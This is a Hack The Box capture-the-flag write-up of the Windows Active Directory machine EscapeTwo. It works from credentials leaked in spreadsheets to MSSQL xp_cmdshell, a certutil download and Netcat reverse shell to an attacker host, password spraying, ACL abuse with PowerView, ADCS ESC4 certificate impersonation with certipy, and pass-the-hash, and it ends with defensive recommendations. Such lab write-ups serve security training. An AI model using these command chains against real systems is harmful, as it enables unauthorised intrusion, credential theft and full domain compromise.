# EscapeTwo — Hack The Box

**Platform:** Hack The Box
**Difficulty:** 🟢 Easy
**OS:** Windows (Active Directory)
**Machine author:** Not confirmed in the screenshots
**Date solved:** 2026
**Techniques:** SMB share with leaked spreadsheets · MSSQL (`sa`) · `xp_cmdshell` → reverse shell · Installation file with leaked credential · Password spraying · BloodHound (`WriteOwner`) · PowerView (`Set-DomainObjectOwner`/`ResetPassword`) · **ADCS ESC4** via `certipy-ad` → Administrator

---

## Table of contents
1. [Reconnaissance](#1-reconnaissance)
2. [Enumeration](#2-enumeration)
3. [Initial access](#3-initial-access--credentials-leaked-in-spreadsheets)
4. [Getting a shell](#4-getting-a-shell)
   - [Privilege escalation](#privilege-escalation--from-ryan-to-administrator-acl-abuse-and-adcs-esc4)
5. [Post-exploitation and flags](#5-post-exploitation-and-flags)
6. [Lessons learned and defensive recommendations](#6-lessons-learned-and-defensive-recommendations)
7. [Glossary of tools and commands](#7-glossary-of-tools-and-commands)
8. [Attack flow](#8-attack-flow)

---

## 1. Reconnaissance

```bash
ping -c 2 10.129.99.96
```

![](Imagenes/01-ping.png)

🛠️ **`ping -c 2`**: sends 2 ICMP echo-requests. Confirms the host is alive and, incidentally, the **TTL** of the reply (127) already gives away that the system is **Windows** (Linux usually replies with TTL 64).

Full TCP port scan:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.99.96
```

![](Imagenes/02-nmap-allports.png)

🛠️ **Nmap** (`-sS` SYN scan, `-Pn` skip host discovery, `--min-rate 5000` forces a high packet rate, `-p-` all 65535 ports, `-n` no DNS resolution): a fast first sweep so no open port is missed before running a slower version scan.

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

🛠️ **`enum-nmap`**: a custom script that parses the Nmap output and automatically builds the `-p` list for the next scan, avoiding copying ports by hand.

> 💡 25 open ports, including **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/GC), 464 (kpasswd), 1433 (MSSQL), 5985/47001 (WinRM)** — an Active Directory domain controller with a **Microsoft SQL Server** instance exposed. That last detail is uncommon and already hints at an entry vector other than the usual SMB/LDAP ones.

Version and default-script scan:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,47001,49664,49665,49666,49667,49689,49690,49695,49702,49724,49734 -oN Ports 10.129.99.96
```

![](Imagenes/04-nmap-version-servicios-dominio-sequel.png)

🛠️ **`-sCV`**: combines the default NSE scripts (`-sC`) with version detection (`-sV`). Nmap's `ms-sql-ntlm-info`/`ms-sql-info` scripts, when hitting port 1433, leak the NetBIOS domain name, the computer name and the exact SQL Server version for free, without authenticating.

```
389/tcp  open  ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
1433/tcp open  ms-sql-s  Microsoft SQL Server 2019 15.00.2000.00; RTM
ssl-cert: Subject: commonName=DC01.sequel.htb
```

> 💡 Domain **`sequel.htb`**, domain controller **`DC01`**. The MSSQL banner itself confirms `NetBIOS_Domain_Name: SEQUEL`, `DNS_Computer_Name: DC01.sequel.htb`.

Adding the domain to `/etc/hosts`:

![](Imagenes/05-etc-hosts-sequel.png)

🛠️ Adding the domain to `/etc/hosts` is essential when working against Active Directory: Kerberos and many Windows services depend on **name resolution**, not just the IP.

## 2. Enumeration

Among the available documentation there's already-extracted content from a spreadsheet, with a visible credential:

![](Imagenes/06-contenido-xlsx-password-rose.png)

```
rose:KxEPkKe6R8su
```

> 💡 This password belongs to the `rose` account. The exact procedure to reach this content is confirmed later when repeating it on another file from the same share: an `.xlsx` is, internally, a **ZIP containing XML**, so simply decompressing it and reading `xl/sharedStrings.xml` reveals all its raw text — no opening password needed, no need to open Excel.

With `rose`'s password we enumerate domain users via RPC:

```bash
rpcclient -U "rose" 10.129.99.96
enumdomusers
```

![](Imagenes/07-rpcclient-enumdomusers-rose.png)

🛠️ **`rpcclient`**: client for Windows' MS-RPC interface. `enumdomusers` lists every domain account along with its RID, requiring nothing more than a valid authenticated session (no admin rights needed).

```
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[michael] rid:[0x44f]
user:[ryan] rid:[0x45a]
user:[oscar] rid:[0x45c]
user:[sql_svc] rid:[0x462]
user:[rose] rid:[0x641]
user:[ca_svc] rid:[0x647]
```

![](Imagenes/08-fichero-users-diccionario.png)

> 💡 We save the usernames to a file to use as a dictionary for the next steps (password spraying). Notice already the account **`ca_svc`** — the `ca_` prefix (Certificate Authority) will be the key hint for the final escalation.

## 3. Initial access — credentials leaked in spreadsheets

We confirm SMB access with `rose` and enumerate the shares:

```bash
netexec smb 10.129.99.96 -u rose -p 'KxEPkKe6R8su'
netexec smb 10.129.99.96 -u rose -p 'KxEPkKe6R8su' --shares
```

![](Imagenes/09-netexec-smb-login-shares-rose.png)

🛠️ **NetExec (`netexec`/`nxc`)**: successor to CrackMapExec. The `--shares` flag lists the SMB shares visible to the authenticated account, along with the permissions held on each (`READ`/`WRITE`).

```
Accounting Department READ
```

> 💡 The share **`Accounting Department`** is readable by `rose`, alongside the usual administrative shares (`C$`, `ADMIN$`, `NETLOGON`, `SYSVOL`, `Users`, `IPC$`). A share named after a department, outside the standard Windows ones, usually hides interesting internal documentation.

```bash
smbclient "//10.129.99.96/Accounting Department" -U 'rose'
get accounts.xlsx
get accounting_2024.xlsx
```

![](Imagenes/10-smbclient-accounting-department-descarga-xlsx.png)

🛠️ **`smbclient`**: interactive SMB client similar to an FTP client (`ls`, `get`, `put`). We download both spreadsheets to analyze them locally.

An `.xlsx` is, in reality, a ZIP. We decompress it to read its raw content:

```bash
unzip accounts.xlsx
```

![](Imagenes/11-unzip-accounts-xlsx.png)

🛠️ Modern Office formats (`.xlsx`, `.docx`, `.pptx`) are **Office Open XML** containers: literally a ZIP file with a folder structure (`xl/`, `docProps/`, etc.) and XML files inside. `unzip` decompresses them like any other ZIP.

```bash
cat xl/sharedStrings.xml
```

![](Imagenes/12-cat-sharedstrings-xml-credenciales.png)

🛠️ **`sharedStrings.xml`**: in the Excel format, every text string appearing in the sheet's cells is stored centrally in this file (to avoid duplication). Reading it directly lets you see the cell contents without needing to open the workbook with a spreadsheet application.

Formatted, it contains a full employee table with username and password:

![](Imagenes/13-tabla-credenciales-angela-oscar-kevin-sa.png)

| Name | Username | Password |
|------|----------|----------|
| Angela Martin | `angela` | `0fwz7Q4mSpurIt99` |
| Oscar Martinez | `oscar` | `86LxLBMgEWaKUnBG` |
| Kevin Malone | `kevin` | `Md9Wlq1E5bZnVDVo` |
| — (`sa@sequel.htb`) | `sa` | `MSSQLP@ssw0rd!` |

> 💡 **Why is this leak so serious?** The spreadsheet, meant for internal accounting use, also includes the credential for the **`sa`** account (System Administrator), SQL Server's default administrator account. It's the equivalent of leaving a database's `root` password in an office document accessible over the network.

## 4. Getting a shell

With `sa:MSSQLP@ssw0rd!` we authenticate directly to the SQL engine:

```bash
mssqlclient.py sequel.htb/sa@10.129.99.96
```

![](Imagenes/14-mssqlclient-sa-login.png)

🛠️ **`mssqlclient.py`** (Impacket): command-line client for Microsoft SQL Server. It lets you authenticate with a username/password (or a hash/Kerberos) and run Transact-SQL queries directly, without needing a graphical client.

`sa` is a server administrator in SQL, which allows enabling `xp_cmdshell` (OS command execution from SQL):

```sql
enable_xp_cmdshell
xp_cmdshell whoami
```

![](Imagenes/15-enable-xp-cmdshell-whoami-sql-svc.png)

```
output: sequel\sql_svc
```

> 💡 **What is `xp_cmdshell` and why does it work?** It's an extended stored procedure in SQL Server that runs arbitrary operating-system commands under the context of the account the SQL service runs as. It has been **disabled by default** for years precisely because of this risk, but any account with the `sysadmin` role (like `sa`) can re-enable it via `sp_configure` + `RECONFIGURE` (which is what `mssqlclient.py`'s `enable_xp_cmdshell` shortcut does). The `whoami` output confirms the SQL process runs as the service account `sequel\sql_svc`, not as SYSTEM — relevant for the later escalation.

We prepare an `nc.exe` to serve over HTTP in order to transfer it to the victim:

![](Imagenes/16-ls-binarios-windows-resources-nc-exe.png)
![](Imagenes/17-nc-listener-4444.png)

🛠️ **`python3 -m http.server`**: spins up a simple HTTP server to serve files from the current directory — a common way to transfer binaries onto a compromised Windows machine without relying on SMB. **`nc -lvnp 4444`**: leaves Netcat listening on port 4444 waiting for the callback connection (reverse shell).

```sql
xp_cmdshell mkdir C:\Temp
xp_cmdshell dir C:\Temp
```

![](Imagenes/18-xp-cmdshell-mkdir-dir-temp.png)

```sql
xp_cmdshell certutil -urlcache -split -f http://10.10.15.31:8081/nc.exe C:\Temp\nc.exe
```

![](Imagenes/19-xp-cmdshell-certutil-descarga-nc-exe.png)

🛠️ **`certutil -urlcache -split -f`**: a legitimate Windows binary (LOLBin) normally used to manage certificates, but which also knows how to download a file from a URL — useful when `curl`/`wget` aren't available and it's better to use tools already present on the system instead of dropping an uncommon external binary.

```sql
xp_cmdshell C:\Temp\nc.exe -e cmd.exe 10.10.15.31 4444
```

![](Imagenes/20-xp-cmdshell-nc-reverse-shell-cmd.png)

🛠️ **`nc.exe -e cmd.exe <IP> <port>`**: launches Netcat in "execute program" mode (`-e`), connecting back to our listener and binding `cmd.exe`'s input/output to that connection — a classic reverse shell. Shell confirmed as `sequel\sql_svc`.

## Privilege escalation — from `ryan` to Administrator (ACL abuse and ADCS ESC4)

Exploring the filesystem we find the SQL Server installation binaries:

```
dir C:\
```

![](Imagenes/21-dir-c-sql2019.png)

```
cd C:\SQL2019\ExpressAdv_ENU
dir
```

![](Imagenes/22-dir-sql2019-expressadv-enu.png)

```
type sql-Configuration.INI
```

![](Imagenes/23-type-sql-configuration-ini-password-sql-svc.png)

```
SQLSVCACCOUNT="SEQUEL\sql_svc"
SQLSVCPASSWORD="WqSZAF6CysDQbGb3"
SAPWD="MSSQLP@ssw0rd!"
```

> 💡 **Why is this here?** When SQL Server's installer runs unattended using an answer file (`.INI`), it writes **every password used during the install** into that same file in plain text — including the service account's (`sql_svc`) and `sa`'s. If that file isn't deleted after install, it stays on disk as a credential treasure chest.

We try that password against every known domain user:

```bash
netexec smb 10.129.99.96 -u users -p 'WqSZAF6CysDQbGb3' --continue
```

![](Imagenes/24-netexec-spray-password-sql-svc-ryan-valido.png)

🛠️ **Password spraying**: trying **one** password against **many** users (the opposite of classic brute-force), which avoids account lockouts from too many failed attempts against a single user. The `--continue` flag makes NetExec keep trying the rest of the users even if one fails.

```
[+] sequel.htb\ryan:WqSZAF6CysDQbGb3
[+] sequel.htb\sql_svc:WqSZAF6CysDQbGb3
```

> 💡 The same service-account password is reused by a human user, `ryan` — a classic credential-hygiene mistake: reusing a technical account's password on a real person's account.

```bash
netexec winrm 10.129.99.96 -u ryan -p 'WqSZAF6CysDQbGb3'
```

![](Imagenes/25-netexec-winrm-ryan-pwn3d.png)

```
WINRM [+] sequel.htb\ryan:WqSZAF6CysDQbGb3 (Pwn3d!)
```

> 🛠️ NetExec's **`(Pwn3d!)`** marker on the WinRM module means that, besides the credential being valid, the user has permission to open an **interactive PowerShell remote session** (they're in the `Remote Management Users` group or are a local admin) — not just valid auth, but real interactive access.

```bash
evil-winrm -u 'ryan' -p 'WqSZAF6CysDQbGb3' -i 10.129.99.96
```

![](Imagenes/26-evil-winrm-ryan-user-txt.png)

🛠️ **Evil-WinRM**: an interactive shell over WinRM (Windows Remote Management), the functional equivalent of PowerShell Remoting driven from Linux. `user.txt` (34 bytes) confirmed on `ryan`'s desktop — first flag. 🔒 *Flag content omitted on purpose.*

We collect the domain with BloodHound using `ryan`'s credential:

```bash
bloodhound-python -u 'ryan' -p 'WqSZAF6CysDQbGb3' -d sequel.htb -ns 10.129.99.96 -c All --zip
```

![](Imagenes/27-bloodhound-python-recoleccion.png)

🛠️ **BloodHound** (`bloodhound-python` collector): maps Active Directory relationships (group membership, ACLs, active sessions, delegations...) as a graph, making it possible to visually find **privilege-escalation paths** that would be very hard to spot manually command by command. `-c All` collects every available collection (sessions, ACLs, objects, etc.).

Loading it into the BloodHound UI, `ryan` has **`WriteOwner`** over the `ca_svc` account:

![](Imagenes/28-bloodhound-writeowner-ryan-ca-svc.png)

> 💡 **What is `WriteOwner` and why does it work?** It's an Active Directory ACL permission that allows changing an object's **owner**. If `ryan` becomes the owner of `ca_svc`, they can grant themselves any other permission over that object — for example `ResetPassword` — without needing any additional domain privilege. It's a classic ACL-abuse chain: `WriteOwner` → take ownership → self-grant more permissions → full control of the object.

We upload **PowerView** (via Evil-WinRM) to abuse that permission from PowerShell:

![](Imagenes/29-ls-powerview-ps1-subida.png)
![](Imagenes/30-evil-winrm-upload-powerview.png)

🛠️ **PowerView** (part of PowerSploit): a set of PowerShell functions to enumerate and manipulate Active Directory objects — the offensive "native Windows" equivalent to BloodHound/Impacket, but run interactively from within the compromised session itself.

```powershell
Set-DomainObjectOwner -Identity "ca_svc" -OwnerIdentity "ryan"
Add-DomainObjectAcl -TargetIdentity "ca_svc" -Rights ResetPassword -PrincipalIdentity "ryan"
$cred = ConvertTo-SecureString "Password123!!" -AsPlainText -Force
Set-DomainUserPassword -Identity "ca_svc" -AccountPassword $cred
```

![](Imagenes/31-powerview-set-domainobjectowner-acl-resetpassword-ca-svc.png)

🛠️ Four chained steps: **`Set-DomainObjectOwner`** changes `ca_svc`'s owner to `ryan` (abusing the already-confirmed `WriteOwner`). **`Add-DomainObjectAcl -Rights ResetPassword`** grants `ryan`, now the owner, the explicit right to reset `ca_svc`'s password. **`ConvertTo-SecureString`** converts a plaintext password into the `SecureString` type PowerShell cmdlets require. **`Set-DomainUserPassword`** applies the new value without needing to know `ca_svc`'s previous password.

```bash
netexec smb 10.129.99.96 -u ca_svc -p 'Password123!!'
```

![](Imagenes/32-netexec-smb-ca-svc-password-valida.png)

Confirmed: `ca_svc`'s new password is valid. The account's name (`ca_svc`, "Certificate Authority service") hints at a link to **ADCS** (Active Directory Certificate Services), so we enumerate certificate templates directly:

```bash
certipy-ad find -u 'ca_svc@sequel.htb' -p 'Password123!!' -dc-ip 10.129.99.96 -stdout
```

![](Imagenes/33-certipy-find-stdout-ca-sequel-dc01.png)

🛠️ **Certipy** (`certipy-ad`): the go-to tool for auditing/exploiting **Active Directory Certificate Services (AD CS)**. The `find` subcommand enumerates certificate authorities, templates, permissions and issuance policies — BloodHound's equivalent, but specialized in the domain's PKI.

BloodHound confirms that `ca_svc` belongs to the **`Cert Publishers`** group:

![](Imagenes/34-bloodhound-ca-svc-memberof-cert-publishers.png)

> 💡 `Cert Publishers` is the group whose members can publish user and computer certificates into the directory — reinforcing that `ca_svc` is legitimately tied to the CA's operation, and therefore a natural pivot target toward an ADCS vulnerability.

```bash
certipy-ad find -u 'ca_svc@sequel.htb' -p 'Password123!!' -dc-ip 10.129.99.96 -stdout -vulnerable
```

![](Imagenes/35-certipy-find-vulnerable-esc4-dundermifflinauthentication.png)

```
Template Name   : DunderMifflinAuthentication
[*] ESC4        : 'CA_SVC' has dangerous permissions
```

> 💡 **What is ESC4 and why does it work?** The **ESC1-ESC16** vulnerabilities (catalogued by Will Schroeder and Lee Christensen in the *Certified Pre-Owned* paper) are dangerous AD CS configurations that allow obtaining certificates impersonating any domain user. **ESC4** happens when a principal has **full control / write** permissions over a certificate template's *object* (not over the certificate itself, but over its configuration in the directory). With that control, the template can be **rewritten** to turn on dangerous settings — such as `ENROLLEE_SUPPLIES_SUBJECT` (the requester supplies their own UPN) together with the Client Authentication extended key usage — and then, with that already-modified template, request a valid certificate for **any UPN**, including `administrator@sequel.htb`.

```bash
certipy-ad template -u 'ca_svc@sequel.htb' -p 'Password123!!' -template 'DunderMifflinAuthentication' -write-default-configuration -dc-ip 10.129.99.96
certipy-ad req -u 'ca_svc@sequel.htb' -p 'Password123!!' -ca 'sequel-DC01-CA' -template 'DunderMifflinAuthentication' -upn 'administrator@sequel.htb' -dc-ip 10.129.99.96
```

![](Imagenes/36-certipy-template-overwrite-req-administrator-pfx.png)

🛠️ **`certipy-ad template`**: rewrites (after backing up) the vulnerable template's configuration to enable UPN impersonation. **`certipy-ad req -upn 'administrator@sequel.htb'`**: requests from the CA, using that now-modified template, a certificate whose UPN field points to Administrator instead of `ca_svc`.

```
Got certificate with UPN 'administrator@sequel.htb'
Saving certificate and private key to 'administrator.pfx'
```

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.99.96
```

![](Imagenes/37-certipy-auth-pfx-nt-hash-administrator.png)

```
Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:🔒 [NT hash omitted on purpose]
```

🛠️ **`certipy-ad auth -pfx`**: uses the certificate (`.pfx` format, bundling the certificate and its private key) to authenticate via **PKINIT** (certificate-based Kerberos authentication), obtain a valid TGT for Administrator and, additionally, recover their **NT hash** from the Kerberos response — never needing Administrator's plaintext password.

```bash
evil-winrm -u 'administrator' -H '🔒 [NT hash omitted on purpose]' -i 10.129.99.96
```

🛠️ **Pass-the-hash**: Evil-WinRM's `-H` authenticates directly using the NTLM hash (no plaintext password needed), since the NTLM protocol only requires the hash to complete the challenge-response.

## 5. Post-exploitation and flags

![](Imagenes/38-evil-winrm-administrator-root-txt.png)

`root.txt` (34 bytes) confirmed on Administrator's desktop — full, credentialed domain compromise. 🔒 *Flag content omitted on purpose.*

## 6. Lessons learned and defensive recommendations

| Vulnerability | Where | Impact |
|----------------|-------|---------|
| Plaintext credentials inside spreadsheets on an SMB share | `Accounting Department` share | Leaks usernames, passwords and SQL Server's `sa` credential |
| SQL Server installation configuration file (`sql-Configuration.INI`) left in place | `C:\SQL2019\ExpressAdv_ENU` | Leaks the `sql_svc` service account's password |
| Password reuse between a service account and a human account | `sql_svc` / `ryan` | Enables direct lateral movement to a user with WinRM access |
| `WriteOwner` permission wrongly granted over a service account | `ryan` → `ca_svc` | Allows taking full control of `ca_svc` and resetting its password |
| Misconfigured AD CS certificate template (**ESC4**) | `DunderMifflinAuthentication` | Anyone with full control over the template can reconfigure it and issue certificates impersonating any user, including Administrator |

- Do not store plaintext credentials in Office documents reachable over the network; remember `.xlsx`/`.docx` are ZIPs and their content is trivially extractable without an opening password.
- Delete installer answer files (`*.INI`) that contain plaintext passwords once any product's installation is complete.
- Never reuse a service account's password on a human user account (or vice versa).
- Strictly audit and restrict which principals hold `WriteOwner`/`GenericAll`/`GenericWrite` over sensitive accounts, especially privileged service accounts (like `ca_svc`, tied to ADCS).
- Periodically review certificate templates with `certipy-ad find -vulnerable` or Certify, and remove full-control/write permissions over templates from any principal that doesn't strictly need them (ESC1-ESC4).
- Disable `xp_cmdshell` unless strictly necessary, and audit which accounts hold the `sysadmin` role on exposed SQL Server instances.

## 7. Glossary of tools and commands

| Tool/Command | What it is | What it was used for here |
|---|---|---|
| `nmap` | Port and service scanner | Discover the 25 open ports and service versions (incl. MSSQL) |
| `enum-nmap` | Custom Nmap-parsing script | Automatically build the port list for the version scan |
| `unzip` | ZIP decompression utility | Decompress `.xlsx` to read its internal XML without opening Excel |
| `rpcclient` | MS-RPC interface client | Enumerate domain users (`enumdomusers`) with a valid account |
| `netexec` (`nxc`) | CrackMapExec's successor | Validate credentials, enumerate shares, password spray, check WinRM access |
| `smbclient` | Interactive SMB client | Download the spreadsheets from the `Accounting Department` share |
| `mssqlclient.py` (Impacket) | MSSQL command-line client | Authenticate as `sa` and run Transact-SQL / `xp_cmdshell` |
| `xp_cmdshell` | SQL Server extended stored procedure | Run operating-system commands from a SQL session |
| `certutil` | Native Windows LOLBin (certificate management) | Download `nc.exe` over HTTP using a tool already present on the system |
| Netcat (`nc.exe`) | Swiss-army-knife networking tool | Obtain a reverse shell from the victim |
| `evil-winrm` | Interactive shell over WinRM | Remote access as `ryan` and, via pass-the-hash, as Administrator |
| `bloodhound-python` | AD data collector for BloodHound | Map ACL relationships and discover `ryan`'s `WriteOwner` over `ca_svc` |
| PowerView (PowerSploit) | PowerShell module to enumerate/abuse AD | Take ownership of `ca_svc` and reset its password |
| `certipy-ad` | AD CS auditing/exploitation tool | Enumerate vulnerable templates (ESC4), rewrite the template and request Administrator's certificate |

## 8. Attack flow

```mermaid
flowchart TD
    A["Enumerate SMB shares\nwith the initial credential"] --> B{"Any Office documents\n(.xlsx/.docx) accessible?"}
    B -- no --> Z["Look for another vector"]
    B -- yes --> C["Decompress the document\nand read sharedStrings.xml\n(no password needed)"]
    C --> D{"Does it contain plaintext\ncredentials?"}
    D -- no --> Z
    D -- yes --> E["Try the credentials against\nexposed services (MSSQL, SMB...)"]
    E --> F{"Is any a sysadmin\naccount on MSSQL?"}
    F -- yes --> G["Enable xp_cmdshell\n→ command execution"]
    G --> H["Transfer a binary and\nget a reverse shell"]
    H --> I["Look for configuration/\ninstallation files\nwith credentials"]
    I --> J{"Is a service account's\npassword reused by\na real user?"}
    J -- yes --> K["Remote access (WinRM)\nas that user"]
    K --> L["Collect the domain\nwith BloodHound"]
    L --> M{"Does the user have\nWriteOwner/GenericAll over\nanother account?"}
    M -- no --> Z
    M -- yes --> N["Take ownership of the account\nand self-grant ResetPassword\n(PowerView)"]
    N --> O["Reset the password\nof the controlled account"]
    O --> P{"Does that account have\ndangerous permissions over\nan ADCS template (ESC4)?"}
    P -- no --> Z
    P -- yes --> Q["Rewrite the template to\nallow UPN impersonation"]
    Q --> R["Request a certificate\nwith Administrator's UPN"]
    R --> S["certipy auth → Administrator's\nNT hash"]
    S --> T["Pass-the-hash →\nfull compromise"]
```

> 💡 **Why each step matters:** this machine chains three credential leaks of different natures (an office document, an installer file, password reuse) before reaching the real escalation vector: an AD permission abuse over a service account tied to the domain's PKI. Whenever a service account shows up with a suggestive name (`ca_svc` → Certificate Authority), it's worth immediately checking with `certipy-ad find -vulnerable` for misconfigured ADCS templates before looking for other, more laborious escalation paths — in a real environment, misconfigured ADCS is one of the most common and least-monitored routes to Domain Admin.

---

*Written by [Arabot](https://github.com/Caan31) · Hack The Box · CPTS practice · 2026*
